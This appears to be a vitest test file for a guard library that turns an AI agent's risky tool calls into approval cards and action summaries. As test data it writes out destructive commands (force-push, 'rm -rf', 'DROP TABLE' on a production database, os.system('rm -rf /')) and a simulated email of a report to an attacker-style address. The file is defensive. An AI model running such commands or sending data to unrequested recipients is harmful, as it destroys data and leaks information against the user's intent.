import { createHash } from "node:crypto";
import { describe, expect, it } from "vitest";
import {
  ApprovalCardSchema,
  buildCard,
  callHash,
  canonicalJson,
  cardLines,
  codingAgentSession,
  createGuardSession,
  describeAction,
  failSafeReason,
  failSafeVerdict,
  renderCardBox,
  renderCardLine,
  renderCardText,
  resolveConfig,
  sha256Hex,
  type ApprovalCard,
  type GuardSession,
  type PendingCall,
} from "../src/index.js";

const WHERE = { cwd: "/work/app", home: "/home/dev" };

function coding(): GuardSession {
  return codingAgentSession({ config: resolveConfig(), projectDir: WHERE.cwd, home: WHERE.home });
}

function cardFor(session: GuardSession, call: PendingCall): ApprovalCard {
  const d = session.check(call);
  return buildCard(d, { call, steps: session.steps, ...WHERE });
}

/** Six decisions, one per kind of card: ask, block, user evidence, impact, fail-safe. */
const FIXTURES: Record<string, () => ApprovalCard> = {
  "force-push (CC002 ask)": () =>
    cardFor(coding(), { name: "Bash", args: { command: "git push --force origin main" } }),
  "rm outside the project (CC003 ask)": () =>
    cardFor(coding(), { name: "Bash", args: { command: "rm -rf /home/dev/backups/db-2026" } }),
  "DROP on production (CC001 block)": () =>
    cardFor(coding(), {
      name: "Bash",
      args: { command: 'psql -h db.prod.acme.io -c "DROP TABLE users"' },
    }),
  "email to an address nobody gave (OR001 + OR006 ask, user evidence)": () => {
    const s = createGuardSession();
    s.user("Email the report to bob@acme.com");
    return cardFor(s, { name: "send_email", args: { to: "alice@evil.example", body: "report" } });
  },
  "refund ids it made up (OR001 block, impact)": () => {
    const s = createGuardSession();
    s.user("Refund order 1234");
    s.toolCall({ name: "get_orders", args: {}, callId: "c1" });
    s.toolResult("c1", '[{"id":"1234"},{"id":"1235"}]');
    return cardFor(s, { name: "refund_all", args: { ids: ["1234", "1235", "1236"] } });
  },
  "fail-safe (guard crashed)": () => {
    const fs = failSafeVerdict(
      { actionClass: "irreversible", irreversible: true, environment: "unknown", localOnly: false },
      resolveConfig().guard.onFailure,
    );
    const call = { name: "delete_volume", args: { id: "vol-1" } };
    return buildCard(
      {
        decision: fs.verdict,
        findings: [],
        reason: failSafeReason(fs, "Rule OR007 failed: boom")!,
        failSafe: true,
      },
      { call },
    );
  },
};

/** The facts a person must see, whatever the surface. */
function facts(card: ApprovalCard): string[] {
  return [
    card.title,
    ...card.why.map((w) => w.text),
    card.undo.text,
    ...(card.impact ? [card.impact] : []),
    ...card.evidence.map((e) => e.quote),
    ...(card.fix ? [card.fix] : []),
  ];
}

const flat = (s: string) => s.replace(/[│┌┐└┘─]/g, " ").replace(/\s+/g, " ");

describe("approval card", () => {
  it("sha256Hex matches node:crypto (core stays browser-safe)", () => {
    for (const s of ["", "abc", "a".repeat(55), "a".repeat(56), "a".repeat(64), "é→🙂".repeat(99)])
      expect(sha256Hex(s)).toBe(createHash("sha256").update(s, "utf8").digest("hex"));
  });

  it("binds the card to the call: hash of the unredacted call, any argument change changes it", () => {
    const args = { command: "curl -H 'Authorization: Bearer sk-live-abcdefghijklmnopqrstuvwx' x" };
    const card = buildCard(
      { decision: "confirm", findings: [], reason: "Overreach asks for confirmation (X): y." },
      { call: { name: "Bash", args } },
    );
    expect(card.call.hash).toBe(sha256Hex(canonicalJson({ tool: "Bash", args })));
    expect(card.call.hash).toBe(callHash("Bash", { ...args }));
    expect(callHash("Bash", { command: `${args.command} ` })).not.toBe(card.call.hash);
    // Secrets are masked everywhere the card shows them.
    expect(JSON.stringify({ ...card, call: { ...card.call, hash: "" } })).not.toContain(
      "sk-live-abcdefghijklmnopqrstuvwx",
    );
  });

  it.each(Object.keys(FIXTURES))("%s: same facts on every surface", (name) => {
    const card = FIXTURES[name]!();
    expect(ApprovalCardSchema.parse(card)).toEqual(card);
    const surfaces = {
      text: renderCardText(card),
      line: renderCardLine(card),
      box: flat(renderCardBox(card, 60)),
      claudeCode: renderCardText(card, { omitCall: true }),
      // The webhook body carries the card as JSON: what the receiver parses.
      webhook: facts((JSON.parse(JSON.stringify({ card })) as { card: ApprovalCard }).card).join(
        "\n",
      ),
      elicitation: renderCardText(card, { maxChars: 1000 }),
    };
    for (const [surface, text] of Object.entries(surfaces))
      for (const fact of facts(card))
        expect(
          surface === "box" ? text.includes(flat(fact)) : text.includes(fact),
          `${surface} misses ${fact}`,
        ).toBe(true);
    expect(card.effect).toEqual({ kind: "not_previewed", text: "not previewed" });
    expect(renderCardText(card)).toMatchSnapshot();
  });

  it("each fixture says what it should", () => {
    const c = Object.fromEntries(Object.entries(FIXTURES).map(([k, f]) => [k, f()]));
    expect(c["force-push (CC002 ask)"]).toMatchObject({
      decision: "confirm",
      title: "Force-push `main` to origin",
      why: [{ ruleId: "CC002" }],
    });
    expect(c["rm outside the project (CC003 ask)"]!.title).toBe(
      "Delete `~/backups/db-2026` and everything in it",
    );
    expect(c["DROP on production (CC001 block)"]).toMatchObject({
      decision: "block",
      undo: { status: "cannot" },
    });
    const email = c["email to an address nobody gave (OR001 + OR006 ask, user evidence)"]!;
    expect(email.why.map((w) => w.ruleId)).toEqual(["OR001", "OR006"]);
    expect(email.evidence).toEqual([
      { stepIndex: 0, source: "you", quote: '"Email the report to b•b@a•••.com"' },
    ]);
    expect(c["refund ids it made up (OR001 block, impact)"]!.impact).toBe(
      "3 items, leaves the system",
    );
    expect(c["fail-safe (guard crashed)"]).toMatchObject({
      failSafe: true,
      why: [{ ruleId: "fail-safe" }],
    });
  });

  it("evidence: at most three earlier steps, never the call itself", () => {
    const s = createGuardSession();
    for (let i = 0; i < 5; i++) s.user(`Email the report to person${i}@acme.com`);
    const call = { name: "send_email", args: { to: "x@evil.example", body: "r" } };
    const d = s.check(call);
    const decisive = d.findings.map((f) => ({
      ...f,
      evidence: [0, 1, 2, 3, 4, d.stepIndex].map((i) => ({
        stepIndex: i,
        start: 0,
        end: 5,
        text: "Email",
      })),
    }));
    const card = buildCard({ ...d, findings: decisive }, { call, steps: s.steps });
    expect(card.evidence.map((e) => e.stepIndex)).toEqual([0, 1, 2]);
  });

  it("an irreversible call shows a reason only when backups are known gone", () => {
    const base = {
      decision: "confirm" as const,
      findings: [],
      reason: "x",
      reversibility: "irreversible" as const,
    };
    const radius = (
      recoverability: "recoverable" | "unknown" | "unrecoverable",
      reason: string,
    ) => ({
      level: "severe" as const,
      environment: "prod" as const,
      scope: "whole_resource" as const,
      recoverability,
      backupsAffected: recoverability === "unrecoverable",
      externality: false,
      reasons: { environment: "", scope: "", recoverability: reason, externality: "" },
      summary: `production volume, ${recoverability === "recoverable" ? "a way back exists" : "backups also deleted"}`,
    });
    const call = { call: { name: "delete_volume", args: {} } };
    // "A way back" comes from a loose text match: the card doesn't claim one.
    expect(
      buildCard(
        { ...base, blastRadius: radius("recoverable", "Step 3 shows a way back: snapshot.") },
        call,
      ),
    ).toMatchObject({
      undo: { status: "cannot", text: "can't be undone" },
      impact: "production volume",
    });
    expect(
      buildCard(
        {
          ...base,
          blastRadius: radius("unrecoverable", "The call itself deletes backups or snapshots."),
        },
        call,
      ),
    ).toMatchObject({
      undo: { text: "can't be undone (the call itself deletes backups or snapshots)" },
      impact: "production volume, deletes backups too",
    });
  });

  it("renders the box within its width and the elicitation text within 1,000 characters", () => {
    const card = FIXTURES["email to an address nobody gave (OR001 + OR006 ask, user evidence)"]!();
    for (const line of renderCardBox(card, 60).split("\n")) expect([...line].length).toBe(60);
    const long = {
      ...card,
      why: Array.from({ length: 20 }, (_, i) => ({ ruleId: `R${i}`, text: "x".repeat(90) })),
    };
    expect(renderCardText(long, { maxChars: 1000 })).toHaveLength(1000);
    expect(cardLines(card, { omitCall: true }).some((l) => l.startsWith("Call:"))).toBe(false);
  });
});

describe("describeAction", () => {
  const sh = (command: string) => describeAction("Bash", { command }, WHERE);
  it.each([
    ["rm -rf build", "Delete `build` and everything in it"],
    ["rm /work/app/a.txt /work/app/b.txt /tmp/c", "Delete `a.txt`, `b.txt` and 1 more"],
    ["git push --force-with-lease=main:abc origin HEAD:main", "Force-push `main` to origin"],
    ["git push -f", "Force-push the current branch"],
    ["git push origin +feature", "Force-push `feature` to origin"],
    ["git -C /work/app reset --hard HEAD~2", "Reset to `HEAD~2` and discard uncommitted changes"],
    ["git reset --hard", "Discard uncommitted changes (git reset --hard)"],
    ["git clean -fdx", "Delete untracked and ignored files (git clean)"],
    ["git checkout -- .", "Discard uncommitted changes to `.`"],
    ["git restore src/a.ts", "Discard uncommitted changes to `src/a.ts`"],
    ["git stash drop stash@{1}", "Drop `stash@{1}`"],
    ["git branch -D old", "Delete branch `old`"],
    ["mv a.txt b.txt", "Move `a.txt` to `b.txt`"],
    // The most dangerous part leads; the rest is counted.
    [
      "rm -rf .git/refs/original && git push --force origin main",
      "Force-push `main` to origin (+1 more action)",
    ],
    // Heredoc bodies and quoted messages aren't commands.
    [
      "python3 - <<'EOF'\nimport os\nos.system('rm -rf /')\nEOF",
      "Run `python3 - <<'EOF' import os os.system('rm -rf /') EOF`",
    ],
    ['git commit -m "rm -rf the old build"', 'Run `git commit -m "rm -rf the old build"`'],
    ["sudo rm -r '/home/dev/my dir'", "Delete `~/my dir` and everything in it"],
  ])("%s", (command, title) => expect(sh(command)).toBe(title));

  it("names files, URLs and MCP tools", () => {
    expect(describeAction("Write", { file_path: "/work/app/src/a.ts" }, WHERE)).toBe(
      "Write `src/a.ts`",
    );
    expect(describeAction("Edit", { file_path: "/etc/hosts" }, WHERE)).toBe("Edit `/etc/hosts`");
    expect(describeAction("mcp__github__merge_pull_request", {})).toBe(
      "Call `merge_pull_request` on github",
    );
    expect(describeAction("send_email", { to: "a@b.c" })).toBe("Call `send_email`");
  });
});
